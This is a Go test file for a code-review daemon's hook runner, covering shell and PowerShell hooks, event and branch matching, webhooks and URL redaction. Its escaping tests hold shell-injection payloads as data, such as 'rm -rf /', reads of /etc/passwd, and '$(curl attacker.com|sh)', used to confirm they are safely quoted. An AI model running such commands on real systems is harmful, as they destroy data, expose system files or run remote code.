package daemon

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net/http"
	"net/http/httptest"
	neturl "net/url"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"go.kenn.io/roborev/internal/config"
	"go.kenn.io/roborev/internal/storage"
)

func TestHookRunnerShutdownStopsHungShellHook(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("requires sh")
	}
	for _, tc := range []struct {
		name, suffix   string
		exitsNaturally bool
	}{
		{"shell running", " wait", false},
		{"child holds output", " exit 7", true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			pidsTmp := filepath.Join(dir, "pids.tmp")
			pidsFile := filepath.Join(dir, "pids")
			command := fmt.Sprintf(
				"echo $((20+22)); sleep 30 & printf '%%d %%d\\n' \"$$\" \"$!\" > %s && mv %s %s;%s",
				ShellEscape(pidsTmp), ShellEscape(pidsTmp), ShellEscape(pidsFile), tc.suffix,
			)
			cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: command}}}
			var logs bytes.Buffer
			b := NewBroadcaster()
			hr := NewHookRunner(NewStaticConfig(cfg), b, log.New(&logs, "", 0))
			hr.shutdownGrace = 200 * time.Millisecond
			shutdown := sync.OnceFunc(hr.Shutdown)
			t.Cleanup(shutdown)
			b.Broadcast(Event{Type: "review.completed"})
			// External subprocesses are invisible to testing/synctest.
			var shellPID, childPID int
			require.Eventually(t, func() bool {
				data, err := os.ReadFile(pidsFile)
				if err != nil {
					return false
				}
				fields := strings.Fields(string(data))
				if len(fields) != 2 {
					return false
				}
				var parseErr error
				shellPID, parseErr = strconv.Atoi(fields[0])
				if parseErr != nil {
					return false
				}
				childPID, parseErr = strconv.Atoi(fields[1])
				return parseErr == nil
			}, 3*time.Second, 10*time.Millisecond)
			child, err := os.FindProcess(childPID)
			require.NoError(t, err)
			t.Cleanup(func() { _ = child.Kill(); _ = child.Release() })
			shellAlive := func() bool {
				return exec.CommandContext(t.Context(), "sh", "-c", "kill -0 "+strconv.Itoa(shellPID)).Run() == nil
			}
			if tc.exitsNaturally {
				require.Eventually(t, func() bool { return !shellAlive() }, 3*time.Second, 10*time.Millisecond)
			}
			done := make(chan struct{})
			go func() { shutdown(); close(done) }()
			require.Eventually(t, func() bool {
				select {
				case <-done:
					return true
				default:
					return false
				}
			}, 3*time.Second, 10*time.Millisecond)
			if tc.exitsNaturally {
				assert.NotContains(t, logs.String(), "Hook stopped at shutdown")
				assert.Contains(t, logs.String(), "Hook error")
			} else {
				assert.Contains(t, logs.String(), "Hook stopped at shutdown")
				assert.Contains(t, logs.String(), "shell killed; child processes may continue")
				assert.False(t, shellAlive())
			}
			assert.Contains(t, logs.String(), "\n42\n")
			assert.Contains(t, logs.String(), fmt.Sprintf("cmd=%q", command))
		})
	}
}

func TestHookRunnerShutdownLetsFastHookFinish(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("requires sh")
	}
	marker := filepath.Join(t.TempDir(), "finished")
	cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: "sleep 0.05; touch " + ShellEscape(marker)}}}
	var logs bytes.Buffer
	b := NewBroadcaster()
	hr := NewHookRunner(NewStaticConfig(cfg), b, log.New(&logs, "", 0))
	hr.shutdownGrace = 2 * time.Second
	b.Broadcast(Event{Type: "review.completed"})
	hr.Shutdown()
	require.ErrorIs(t, hr.shellCtx.Err(), context.Canceled)
	assert.FileExists(t, marker)
	assert.NotContains(t, logs.String(), "Hook stopped at shutdown")
}

func TestHookRunnerWaitsForBackgroundOutput(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("requires sh")
	}
	marker := filepath.Join(t.TempDir(), "finished")
	command := fmt.Sprintf("(sleep 2; echo late-output; touch %s) &", ShellEscape(marker))
	cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: command}}}
	var logs bytes.Buffer
	b := NewBroadcaster()
	hr := NewHookRunner(NewStaticConfig(cfg), b, log.New(&logs, "", 0))
	b.Broadcast(Event{Type: "review.completed"})
	hr.WaitUntilIdle()
	hr.Stop()
	assert.FileExists(t, marker)
	assert.Contains(t, logs.String(), "): late-output\n")
}

func TestHookRunnerShutdownStopsPowerShellHook(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("requires PowerShell on Windows")
	}
	dir := t.TempDir()
	markerTmp := filepath.Join(dir, "started.tmp")
	marker := filepath.Join(dir, "started")
	finished := filepath.Join(dir, "finished")
	script := filepath.Join(dir, "child.ps1")
	childScript := "Write-Output child-ready; [IO.File]::WriteAllText(" + ShellEscape(markerTmp) + ", [string]$PID); [IO.File]::Move(" + ShellEscape(markerTmp) + ", " + ShellEscape(marker) + "); Start-Sleep -Seconds 30; [IO.File]::WriteAllText(" + ShellEscape(finished) + ", 'done')"
	require.NoError(t, os.WriteFile(script, []byte(childScript), 0o600))
	command := "& powershell.exe -NoProfile -ExecutionPolicy Bypass -File " + ShellEscape(script)
	cfg := &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: command}}}
	var logs bytes.Buffer
	b := NewBroadcaster()
	hr := NewHookRunner(NewStaticConfig(cfg), b, log.New(&logs, "", 0))
	hr.shutdownGrace = 200 * time.Millisecond
	shutdown := sync.OnceFunc(hr.Shutdown)
	t.Cleanup(shutdown)
	b.Broadcast(Event{Type: "review.completed"})
	// External subprocesses are invisible to testing/synctest.
	var pid int
	require.Eventually(t, func() bool {
		data, err := os.ReadFile(marker)
		if err != nil {
			return false
		}
		var parseErr error
		pid, parseErr = strconv.Atoi(strings.TrimSpace(string(data)))
		return parseErr == nil
	}, 10*time.Second, 10*time.Millisecond)
	child, err := os.FindProcess(pid)
	require.NoError(t, err)
	t.Cleanup(func() { _ = child.Kill(); _ = child.Release() })
	done := make(chan struct{})
	go func() { shutdown(); close(done) }()
	require.Eventually(t, func() bool {
		select {
		case <-done:
			return true
		default:
			return false
		}
	}, 5*time.Second, 10*time.Millisecond)
	assert.NoFileExists(t, finished)
	assert.Contains(t, logs.String(), fmt.Sprintf("Hook stopped at shutdown (cmd=%q", command))
	assert.Contains(t, logs.String(), "shell killed; child processes may continue")
	assert.Contains(t, logs.String(), "child-ready")
}

// setupRunner initializes a HookRunner and Broadcaster for testing.
func setupRunner(t *testing.T, cfg *config.Config) (*HookRunner, Broadcaster) {
	t.Helper()
	b := NewBroadcaster()
	hr := NewHookRunner(NewStaticConfig(cfg), b, log.Default())
	t.Cleanup(hr.Stop)
	return hr, b
}

// noopCmd returns a platform-appropriate no-op shell command.
func noopCmd() string {
	if runtime.GOOS == "windows" {
		return "Write-Output ok"
	}
	return "true"
}

// touchCmd returns a platform-appropriate shell command to create a file.
// Uses forward slashes on Windows to avoid TOML/shell escaping issues.
func touchCmd(path string) string {
	if runtime.GOOS == "windows" {
		// runHook uses PowerShell on Windows, so use PowerShell commands directly.
		// Use forward slashes — PowerShell resolves them correctly.
		return "New-Item -ItemType File -Force -Path '" + filepath.ToSlash(path) + "'"
	}
	return "touch " + path
}

type gatedHookConfig struct {
	cfg     *config.Config
	once    sync.Once
	entered chan struct{}
	release chan struct{}
}

func (g *gatedHookConfig) Config() *config.Config {
	g.once.Do(func() {
		close(g.entered)
		<-g.release
	})
	return g.cfg
}

func TestHookRunnerFiresEveryEventInBurst(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		const eventCount = 60
		dir := t.TempDir()
		g := &gatedHookConfig{
			cfg:     &config.Config{Hooks: []config.HookConfig{{Event: "review.completed", Command: touchCmd(filepath.Join(dir, "job-{job_id}"))}}},
			entered: make(chan struct{}), release: make(chan struct{}),
		}
		b := NewBroadcaster()
		hr := NewHookRunner(g, b, log.Default())
		t.Cleanup(hr.Stop)
		release := sync.OnceFunc(func() { close(g.release) })
		t.Cleanup(release)
		b.Broadcast(Event{Type: "review.completed", JobID: 0})
		<-g.entered
		for i := 1; i < eventCount; i++ {
			b.Broadcast(Event{Type: "review.completed", JobID: int64(i)})
		}
		release()
		hr.WaitUntilIdle()
		for i := range eventCount {
			_, err := os.Stat(filepath.Join(dir, fmt.Sprintf("job-%d", i)))
			assert.NoError(t, err)
		}
	})
}

// pwdCmd returns a platform-appropriate shell command to write the cwd to a file.
func pwdCmd(path string) string {
	if runtime.GOOS == "windows" {
		return "[IO.File]::WriteAllText('" + filepath.ToSlash(path) + "', (Get-Location).Path)"
	}
	return "pwd > " + path
}

func TestMatchEvent(t *testing.T) {
	tests := []struct {
		pattern   string
		eventType string
		want      bool
	}{
		{"review.failed", "review.failed", true},
		{"review.completed", "review.completed", true},
		{"review.failed", "review.completed", false},
		{"review.*", "review.failed", true},
		{"review.*", "review.completed", true},
		{"review.*", "review.started", true},
		{"review.*", "other.event", false},
		{"other.*", "review.failed", false},
	}

	for _, tt := range tests {
		got := matchEvent(tt.pattern, tt.eventType)
		if got != tt.want {
			assert.Condition(t, func() bool {
				return false
			}, "matchEvent(%q, %q) = %v, want %v", tt.pattern, tt.eventType, got, tt.want)
		}
	}
}

func TestMatchBranch(t *testing.T) {
	tests := []struct {
		name     string
		patterns []string
		branch   string
		want     bool
	}{
		{"empty allowlist matches any", nil, "main", true},
		{"empty allowlist matches empty branch", nil, "", true},
		{"exact match", []string{"main"}, "main", true},
		{"exact mismatch", []string{"main"}, "develop", false},
		{"prefix is not a substring match", []string{"main"}, "main2", false},
		{"filter set, empty branch fails closed", []string{"main"}, "", false},
		{"glob matches", []string{"release/*"}, "release/1.2", true},
		{"glob does not cross slash", []string{"release/*"}, "release/1/2", false},
		{"any pattern in the list matches", []string{"main", "release/*"}, "release/9", true},
		{"malformed pattern never matches", []string{"["}, "main", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			assert.Equal(t, tt.want, matchBranch(tt.patterns, tt.branch))
		})
	}
}

func TestInterpolate(t *testing.T) {
	event := Event{
		JobID:    42,
		Repo:     "/home/user/myrepo",
		RepoName: "myrepo",
		SHA:      "abc123def456",
		Agent:    "codex",
		Verdict:  "F",
		Findings: "High — missing input validation in handler",
		Error:    "agent timeout",
	}

	tests := []struct {
		cmd  string
		want string
	}{
		{
			"echo {job_id} {sha}",
			"echo 42 'abc123def456'",
		},
		{
			"notify --repo {repo_name} --verdict {verdict}",
			"notify --repo 'myrepo' --verdict 'F'",
		},
		{
			"log {error}",
			"log 'agent timeout'",
		},
		{
			`echo "{error}"`,
			`echo "'agent timeout'"`,
		},
		{
			"process {findings}",
			"process 'High — missing input validation in handler'",
		},
		{
			"",
			"",
		},
	}

	for _, tt := range tests {
		got := interpolate(tt.cmd, event)
		assert.Equal(t, tt.want, got, "interpolate(%q)", tt.cmd)
	}

	event.Verdict = ""
	assert.Equal(t, "echo ''", interpolate("echo {verdict}", event))
}

func TestInterpolateShellInjection(t *testing.T) {
	// Test with payloads that attempt to break out of quoting and execute commands.
	// We assert safety properties rather than exact output to avoid testing
	// ShellEscape against itself.
	payloads := []string{
		"'; rm -rf / #",
		"`rm -rf /`",
		"$(rm -rf /)",
		"a; echo pwned",
		"a & echo pwned",
		"a | cat /etc/passwd",
	}

	for _, payload := range payloads {
		// Test via both {error} and {findings} since findings contain arbitrary agent output
		event := Event{JobID: 1, Repo: "/repo", Error: payload, Findings: payload}
		got := interpolate("echo {error}", event)
		gotFindings := interpolate("echo {findings}", event)

		for _, result := range []string{got, gotFindings} {
			prefix := "echo "
			if !strings.HasPrefix(result, prefix) || len(result) <= len(prefix)+1 {
				require.Condition(t, func() bool {
					return false
				}, "payload %q: unexpected format (too short or wrong prefix): %q", payload, result)
			}
			val := result[len(prefix):]
			if val[0] != '\'' || val[len(val)-1] != '\'' {
				assert.Condition(t, func() bool {
					return false
				}, "payload %q: not single-quoted: %q", payload, result)
			}
			substr := payload[:4]
			if !strings.Contains(val, substr) {
				assert.Condition(t, func() bool {
					return false
				}, "payload %q: escaped value doesn't contain expected substring %q: %q", payload, substr, val)
			}
		}
	}
}

func TestShellEscape(t *testing.T) {
	var tests []struct {
		in   string
		want string
	}
	if runtime.GOOS == "windows" {
		tests = []struct {
			in   string
			want string
		}{
			{"hello", "'hello'"},
			{"", "''"},
			{"it's", "'it''s'"},
			{"a;b", "'a;b'"},
			{`say "hi"`, `'say "hi"'`},
			{"%PATH%", "'%PATH%'"},
		}
	} else {
		tests = []struct {
			in   string
			want string
		}{
			{"hello", "'hello'"},
			{"", "''"},
			{"it's", "'it'\"'\"'s'"},
			{"a;b", "'a;b'"},
		}
	}
	for _, tt := range tests {
		got := ShellEscape(tt.in)
		if got != tt.want {
			assert.Condition(t, func() bool {
				return false
			}, "ShellEscape(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}

	// Verify injection payloads are properly enclosed in quotes on all platforms
	injections := []string{
		"'; rm -rf /",
		"`rm -rf /`",
		"$(cat /etc/passwd)",
		"a; echo pwned",
	}
	for _, payload := range injections {
		got := ShellEscape(payload)
		if len(got) < 2 {
			require.Condition(t, func() bool {
				return false
			}, "ShellEscape(%q) too short: %q", payload, got)
		}
		if got[0] != '\'' || got[len(got)-1] != '\'' {
			assert.Condition(t, func() bool {
				return false
			}, "ShellEscape(%q) not single-quoted: %q", payload, got)
		}
	}
}

func TestBeadsCommand(t *testing.T) {
	event := Event{
		Type:     "review.failed",
		JobID:    7,
		Repo:     "/home/user/myrepo",
		RepoName: "myrepo",
		SHA:      "abc123def456",
		Agent:    "codex",
		Error:    "timeout",
	}

	cmd := beadsCommand(event)
	if cmd == "" {
		require.Condition(t, func() bool {
			return false
		}, "expected non-empty command for review.failed")
	}
	if !strings.Contains(cmd, "bd create") {
		assert.Condition(t, func() bool {
			return false
		}, "expected bd create in command, got %q", cmd)
	}
	if !strings.Contains(cmd, "roborev show 7") {
		assert.Condition(t, func() bool {
			return false
		}, "expected 'roborev show 7' in command, got %q", cmd)
	}

	// Completed with pass should return empty
	event.Type = "review.completed"
	event.Verdict = "P"
	cmd = beadsCommand(event)
	if cmd != "" {
		assert.Condition(t, func() bool {
			return false
		}, "expected empty command for passing review, got %q", cmd)
	}

	// Completed with fail should return a command
	event.Verdict = "F"
	cmd = beadsCommand(event)
	if cmd == "" {
		require.Condition(t, func() bool {
			return false
		}, "expected non-empty command for failing review")
	}
	if !strings.Contains(cmd, "-p 2") {
		assert.Condition(t, func() bool {
			return false
		}, "expected priority 2 for failing review, got %q", cmd)
	}
	if !strings.Contains(cmd, "roborev fix 7") {
		assert.Condition(t, func() bool {
			return false
		}, "expected 'roborev fix' hint in failing review command, got %q", cmd)
	}
}

func TestBeadsCommandShortSHA(t *testing.T) {
	event := Event{
		Type:     "review.failed",
		JobID:    1,
		Repo:     "/repo",
		RepoName: "repo",
		SHA:      "abcdef1234567890",
	}
	cmd := beadsCommand(event)
	if !strings.Contains(cmd, "abcdef1") {
		assert.Condition(t, func() bool {
			return false
		}, "expected truncated SHA in command, got %q", cmd)
	}
	if strings.Contains(cmd, "abcdef1234567890") {
		assert.Condition(t, func() bool {
			return false
		}, "expected SHA to be truncated, got %q", cmd)
	}
}

func TestBeadsCommandShellEscape(t *testing.T) {
	event := Event{
		Type:     "review.failed",
		JobID:    1,
		Repo:     "/repo",
		RepoName: "$(curl attacker.com|sh)",
		SHA:      "abc123",
	}
	cmd := beadsCommand(event)
	// Must use single quotes so the shell does not expand $()
	if strings.Contains(cmd, `"$(curl`) {
		assert.Condition(t, func() bool {
			return false
		}, "title must not be double-quoted; got %q", cmd)
	}
	if !strings.Contains(cmd, "'") {
		assert.Condition(t, func() bool {
			return false
		}, "title should be single-quoted; got %q", cmd)
	}
}

func TestResolveCommand(t *testing.T) {
	event := Event{
		Type:  "review.failed",
		JobID: 5,
		Repo:  "/repo",
		SHA:   "abc123",
		Agent: "codex",
	}

	// Custom command
	hook := config.HookConfig{
		Event:   "review.failed",
		Command: "echo {job_id}",
	}
	cmd := resolveCommand(hook, event)
	if cmd != "echo 5" {
		assert. // job_id is numeric, not shell-escaped
			Condition(t, func() bool {
				return false
			}, "expected 'echo 5', got %q", cmd)
	}

	// Beads type
	hook = config.HookConfig{
		Event: "review.failed",
		Type:  "beads",
	}
	cmd = resolveCommand(hook, event)
	if cmd == "" {
		assert.Condition(t, func() bool {
			return false
		}, "expected non-empty beads command")
	}
}

func TestHookRunnerFiresHooks(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "hook-fired")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{
				Event:   "review.completed",
				Command: touchCmd(markerFile),
			},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(Event{
		Type:     "review.completed",
		TS:       time.Now(),
		JobID:    1,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "abc123",
		Agent:    "test",
		Verdict:  "P",
	})

	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}

func TestHookRunnerGoalReviewEvents(t *testing.T) {
	assert := assert.New(t)
	tmpDir := t.TempDir()
	goalMarker := filepath.Join(tmpDir, "goal-hook")
	codeMarker := filepath.Join(tmpDir, "code-hook")
	events := make(chan Event, 1)
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var event Event
		assert.NoError(json.NewDecoder(r.Body).Decode(&event))
		events <- event
		w.WriteHeader(http.StatusNoContent)
	}))
	t.Cleanup(server.Close)
	hr, broadcaster := setupRunner(t, &config.Config{Hooks: []config.HookConfig{
		{Event: "goal_review.completed", Command: touchCmd(goalMarker)},
		{Event: "goal_review.*", Type: "webhook", URL: server.URL},
		{Event: "review.*", Command: touchCmd(codeMarker)},
	}})
	broadcaster.Broadcast(Event{
		Type: "goal_review.completed", JobID: 7, Repo: tmpDir,
		SHA: strings.Repeat("a", 64), Verdict: "F", Findings: "Missing acceptance criteria",
	})
	hr.WaitUntilIdle()
	assert.FileExists(goalMarker)
	assert.NoFileExists(codeMarker)
	require.Len(t, events, 1)
	event := <-events
	assert.Equal("goal_review.completed", event.Type)
	assert.EqualValues(7, event.JobID)
	assert.Equal("Missing acceptance criteria", event.Findings)

	assert.Empty(beadsCommand(event), "code-review issue hooks do not process intent findings")
	_, create := kataCreateRequest(config.HookConfig{Type: "kata"}, event, kataCommit{})
	assert.False(create, "goal-review findings must not feed back into the watched task graph")
}

func TestHookRunnerWorkingDirectory(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "pwd-test")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{
				Event:   "review.failed",
				Command: pwdCmd(markerFile),
			},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(Event{
		Type:     "review.failed",
		TS:       time.Now(),
		JobID:    1,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "abc",
		Agent:    "test",
		Error:    "fail",
	})

	hr.WaitUntilIdle()
	data, err := os.ReadFile(markerFile)
	require.NoError(t, err)
	require.NotEmpty(t, data)
	dataStr := string(data)

	got := filepath.Clean(strings.TrimSpace(dataStr))
	want := filepath.Clean(tmpDir)
	// On Windows, resolve 8.3 short paths to long paths for comparison
	if runtime.GOOS == "windows" {
		if g, err := filepath.EvalSymlinks(got); err == nil {
			got = g
		}
		if w, err := filepath.EvalSymlinks(want); err == nil {
			want = w
		}
	}
	equal := got == want
	if runtime.GOOS == "windows" {
		equal = strings.EqualFold(got, want)
	}
	if !equal {
		assert.Condition(t, func() bool {
			return false
		}, "hook ran in %q, want %q", got, want)
	}
}

func TestHookRunnerNoMatchDoesNotFire(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "should-not-exist")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{
				Event:   "review.completed",
				Command: touchCmd(markerFile),
			},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)

	// Send a failed event - hook is only for completed
	broadcaster.Broadcast(Event{
		Type:     "review.failed",
		TS:       time.Now(),
		JobID:    1,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "abc",
		Agent:    "test",
		Error:    "fail",
	})

	hr.WaitUntilIdle()
	if _, err := os.Stat(markerFile); err == nil {
		require.Condition(t, func() bool {
			return false
		}, "hook should not have fired for non-matching event")
	}
}

func TestHookRunnerBranchFilter(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "branch-hook-fired")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{
				Event:    "review.completed",
				Branches: []string{"main"},
				Command:  touchCmd(markerFile),
			},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)

	// A review on a branch outside the allowlist must not fire the hook.
	broadcaster.Broadcast(Event{
		Type:     "review.completed",
		TS:       time.Now(),
		JobID:    1,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "abc",
		Branch:   "feature/x",
		Agent:    "test",
		Verdict:  "F",
	})
	hr.WaitUntilIdle()
	assert.NoFileExists(t, markerFile, "hook should not fire for a branch outside the allowlist")

	// The same hook fires once the review runs on an allowed branch.
	broadcaster.Broadcast(Event{
		Type:     "review.completed",
		TS:       time.Now(),
		JobID:    2,
		Repo:     tmpDir,
		RepoName: "test",
		SHA:      "def",
		Branch:   "main",
		Agent:    "test",
		Verdict:  "F",
	})
	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}

func TestHookRunnerWebhookPostsEventJSON(t *testing.T) {
	type webhookRequest struct {
		header http.Header
		event  map[string]any
	}

	reqCh := make(chan webhookRequest, 1)
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		defer r.Body.Close()

		var payload map[string]any
		if err := json.NewDecoder(r.Body).Decode(&payload); err != nil {
			assert.Condition(t, func() bool {
				return false
			}, "decode webhook payload: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}

		reqCh <- webhookRequest{header: r.Header.Clone(), event: payload}
		w.WriteHeader(http.StatusNoContent)
	}))
	defer server.Close()

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Type: "webhook", URL: server.URL},
		},
	}

	hr, broadcaster := setupRunner(t, cfg)
	broadcaster.Broadcast(Event{
		Type:     "review.completed",
		TS:       time.Date(2026, 2, 25, 14, 30, 0, 0, time.UTC),
		JobID:    42,
		Repo:     "/Users/wesm/code/roborev",
		RepoName: "roborev",
		SHA:      "abc123def456",
		Agent:    "claude-code",
		Verdict:  "F",
		Findings: "Missing validation in handler",
	})

	hr.WaitUntilIdle()

	select {
	case req := <-reqCh:
		if got := req.header.Get("Content-Type"); got != "application/json" {
			require.Condition(t, func() bool {
				return false
			}, "content-type = %q, want application/json", got)
		}
		if got := req.event["type"]; got != "review.completed" {
			require.Condition(t, func() bool {
				return false
			}, "type = %v, want review.completed", got)
		}
		if got := req.event["ts"]; got != "2026-02-25T14:30:00Z" {
			require.Condition(t, func() bool {
				return false
			}, "ts = %v, want 2026-02-25T14:30:00Z", got)
		}
		if got := req.event["job_id"]; got != float64(42) {
			require.Condition(t, func() bool {
				return false
			}, "job_id = %v, want 42", got)
		}
		if got := req.event["findings"]; got != "Missing validation in handler" {
			require.Condition(t, func() bool {
				return false
			}, "findings = %v, want webhook payload to include findings", got)
		}
	case <-time.After(2 * time.Second):
		require.Condition(t, func() bool {
			return false
		}, "timed out waiting for webhook request")
	}
}

func TestHookRunnerWebhookLogsHTTPError(t *testing.T) {
	var buf bytes.Buffer
	logger := log.New(&buf, "", 0)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "boom", http.StatusBadGateway)
	}))
	defer server.Close()

	webhookURL, err := neturl.Parse(server.URL)
	if err != nil {
		require.Condition(t, func() bool {
			return false
		}, "parse server URL: %v", err)
	}
	webhookURL.User = neturl.UserPassword("token", "secret")
	webhookURL.Path = "/services/team/webhook"
	webhookURL.RawQuery = "api_key=12345"
	webhookURL.Fragment = "frag"

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.failed", Type: "webhook", URL: webhookURL.String()},
		},
	}

	hr := &HookRunner{cfgGetter: NewStaticConfig(cfg), logger: logger}
	hr.handleEvent(Event{
		Type:  "review.failed",
		JobID: 7,
		Repo:  t.TempDir(),
		Error: "agent timeout",
	})

	hr.wg.Wait()

	logOutput := buf.String()
	if !strings.Contains(logOutput, "Webhook error") {
		require.Condition(t, func() bool {
			return false
		}, "expected webhook error log, got %q", logOutput)
	}
	if !strings.Contains(logOutput, "502 Bad Gateway") {
		require.Condition(t, func() bool {
			return false
		}, "expected HTTP status in log, got %q", logOutput)
	}
	if strings.Contains(logOutput, "token") || strings.Contains(logOutput, "secret") {
		require.Condition(t, func() bool {
			return false
		}, "expected credentials to be redacted from log, got %q", logOutput)
	}
	if strings.Contains(logOutput, "api_key") || strings.Contains(logOutput, "12345") || strings.Contains(logOutput, "frag") {
		require.Condition(t, func() bool {
			return false
		}, "expected query string and fragment to be redacted from log, got %q", logOutput)
	}
	if !strings.Contains(logOutput, "/...") {
		require.Condition(t, func() bool {
			return false
		}, "expected redacted path in log, got %q", logOutput)
	}
	if strings.Contains(logOutput, "/services") {
		require.Condition(t, func() bool {
			return false
		}, "expected path segments to be fully redacted, got %q", logOutput)
	}
}

func TestRedactWebhookURL(t *testing.T) {
	tests := []struct {
		name string
		in   string
		want string
	}{
		{
			name: "userinfo query and fragment are removed",
			in:   "https://token:secret@example.com/services/team/webhook?api_key=123#frag",
			want: "https://example.com/...",
		},
		{
			name: "single path segment is fully redacted",
			in:   "https://example.com/webhook",
			want: "https://example.com/...",
		},
		{
			name: "no path is preserved as-is",
			in:   "https://example.com",
			want: "https://example.com",
		},
		{
			name: "invalid URL is hidden",
			in:   "://token@example.com",
			want: "<invalid webhook url>",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := redactWebhookURL(tt.in); got != tt.want {
				require.Condition(t, func() bool {
					return false
				}, "redactWebhookURL(%q) = %q, want %q", tt.in, got, tt.want)
			}
		})
	}
}

func TestRedactURLError(t *testing.T) {
	inner := fmt.Errorf("connection refused")
	urlErr := &neturl.Error{
		Op:  "Post",
		URL: "https://hooks.example.com/secret-token",
		Err: inner,
	}

	got := redactURLError(urlErr)
	if !errors.Is(got, inner) {
		require.Condition(t, func() bool {
			return false
		}, "expected inner error, got %v", got)
	}
	if strings.Contains(got.Error(), "secret-token") {
		require.Condition(t, func() bool {
			return false
		}, "redacted error still contains secret")
	}

	plain := fmt.Errorf("some other error")
	if !errors.Is(redactURLError(plain), plain) {
		require.Condition(t, func() bool {
			return false
		}, "non-url.Error should be returned as-is")
	}
}

func TestHooksSliceNotAliased(t *testing.T) {
	// Verify that repo hooks don't leak into the global config's Hooks slice
	tmpDir := t.TempDir()
	markerGlobal := filepath.Join(tmpDir, "global-fired")
	markerRepo := filepath.Join(tmpDir, "repo-fired")

	globalHooks := []config.HookConfig{
		{Event: "review.failed", Command: touchCmd(markerGlobal)},
	}
	cfg := &config.Config{
		Hooks: globalHooks,
	}

	// Write a repo config with an additional hook
	repoDir := t.TempDir()
	writeRepoConfig(t, repoDir, `
[[hooks]]
event = "review.failed"
command = "`+touchCmd(markerRepo)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	// Fire event for the repo
	broadcaster.Broadcast(Event{
		Type:  "review.failed",
		TS:    time.Now(),
		JobID: 1,
		Repo:  repoDir,
		SHA:   "abc",
		Agent: "test",
		Error: "fail",
	})

	hr.WaitUntilIdle()
	require.FileExists(t, markerRepo)

	// The global config's Hooks slice must still have exactly 1 element
	if len(cfg.Hooks) != 1 {
		assert.Condition(t, func() bool {
			return false
		}, "global Hooks slice was mutated: len=%d, want 1", len(cfg.Hooks))
	}
}

func TestHookRunnerGlobalAndRepoHooksBothFire(t *testing.T) {
	// Both global and per-repo hooks should fire for the same event
	globalDir := t.TempDir()
	repoDir := t.TempDir()
	globalMarker := filepath.Join(globalDir, "global-fired")
	repoMarker := filepath.Join(repoDir, "repo-fired")

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.failed", Command: touchCmd(globalMarker)},
		},
	}

	// Write repo config with its own hook
	writeRepoConfig(t, repoDir, `
[[hooks]]
event = "review.failed"
command = "`+touchCmd(repoMarker)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(Event{
		Type:  "review.failed",
		TS:    time.Now(),
		JobID: 1,
		Repo:  repoDir,
		SHA:   "abc",
		Agent: "test",
		Error: "fail",
	})

	hr.WaitUntilIdle()
	assert.FileExists(t, globalMarker)
	assert.FileExists(t, repoMarker)
}

func TestHookRunnerRepoOnlyHooks(t *testing.T) {
	// Repo hooks fire even when there are no global hooks
	repoDir := t.TempDir()
	markerFile := filepath.Join(repoDir, "repo-only")

	cfg := &config.Config{} // no global hooks

	writeRepoConfig(t, repoDir, `
[[hooks]]
event = "review.completed"
command = "`+touchCmd(markerFile)+`"
`)

	hr, broadcaster := setupRunner(t, cfg)

	broadcaster.Broadcast(Event{
		Type:    "review.completed",
		TS:      time.Now(),
		JobID:   1,
		Repo:    repoDir,
		SHA:     "abc",
		Agent:   "test",
		Verdict: "P",
	})

	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}

func TestHookRunnerRepoHookDoesNotFireForOtherRepo(t *testing.T) {
	// A repo's hooks should not fire for events from a different repo
	repoA := t.TempDir()
	repoB := t.TempDir()
	markerFile := filepath.Join(repoA, "should-not-exist")

	cfg := &config.Config{} // no global hooks

	// Only repoA has hooks
	writeRepoConfig(t, repoA, `
[[hooks]]
event = "review.failed"
command = "`+touchCmd(markerFile)+`"
`)

